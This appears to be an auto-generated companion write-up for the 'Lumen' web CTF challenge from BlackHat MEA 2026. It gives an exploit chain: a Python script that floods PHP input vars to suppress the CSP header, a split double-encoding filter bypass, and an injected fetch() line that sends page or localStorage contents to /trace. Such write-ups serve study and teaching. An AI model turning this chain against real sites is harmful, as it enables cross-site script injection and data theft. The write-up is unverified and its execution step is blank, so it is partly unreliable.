# Lumen -- BlackHat MEA 2026

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-05921384325EE774`
> Repository: secopssite/BHMEA26
> Original path: web/lumen.md
> Source: https://github.com/secopssite/BHMEA26/blob/7e278d8e33cd04d0400bafc796f344bdaf561650/web/lumen.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `xss`
**Platform:** Unknown
**Difficulty:** medium

## Description

A PHP app whose CSP blocks normal XSS. Chain: kill the CSP by forcing a PHP startup error before the header() call, land XSS via a split-escape filter bypass, and exfiltrate through the app's own /trace store.

## Concept

A PHP app whose CSP blocks normal XSS. Chain: kill the CSP by forcing a PHP startup error before the header() call, land XSS via a split-escape filter bypass, and exfiltrate through the app's own /trace store.

## Objective

Reproduce the documented solution for Lumen -- BlackHat MEA 2026 and recover the flag.

## Prerequisites

- Install: sudo apt install -y curl python3 && pip3 install requests

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 1. Remove the CSP header (>1000 GET vars)
- 3. Exfiltrate via /trace
- 3. Exfiltrate via /trace (command 2)
- Official detail (from the author writeup)

## Tools

curl, python, file

## Phases

### analysis: 1. Remove the CSP header (>1000 GET vars)

PHP's max_input_vars defaults to 1000. Sending >1000 GET parameters triggers a startup error before the header('Content-Security-Policy: …') line runs → no CSP → inline allowed.

```python
import requests
params = {f"a{i}": "1" for i in range(1100)}
r = requests.get("http://HOST/page.php", params=params)
print("CSP present?", "content-security-policy" in {k.lower() for k in r.headers})  # -> False
```

### exfiltration: 3. Exfiltrate via /trace

Use the app's own /trace endpoint as a same-origin store: exploit.py in the challenge folder ties the three steps together.

```javascript
fetch('/trace?d=' + encodeURIComponent(document.body.innerText))   // injected JS
```

### exfiltration: 3. Exfiltrate via /trace (command 2)

Use the app's own /trace endpoint as a same-origin store: exploit.py in the challenge folder ties the three steps together.

```bash
curl -s "http://HOST/trace"      # read back the stored secret -> flag
```

### analysis: Official detail (from the author writeup)

The split percent-encoding is recombined by two decoding passes into a path character the filter never sees; exceeding max_input_vars with output_buffering=0 emits output before the CSP header; an img onerror handler reads localStorage.flag and posts it to /trace.

**Expected:** Filter bypass : split "%3" + "c..." recombined across DOUBLE URL decoding -> a path char
PHP limit     : max_input_vars = 1000  -> send 1001 vars
Buffering     : output_buffering = 0    -> output before headers -> CSP never applied
Execution     : 
Source        : localStorage.flag
Sink          : /trace

## Source

- Repository: `secopssite/BHMEA26`
- Path: `web/lumen.md`
- Commit: `7e278d8e33cd04d0400bafc796f344bdaf561650`
- URL: https://github.com/secopssite/BHMEA26/blob/7e278d8e33cd04d0400bafc796f344bdaf561650/web/lumen.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
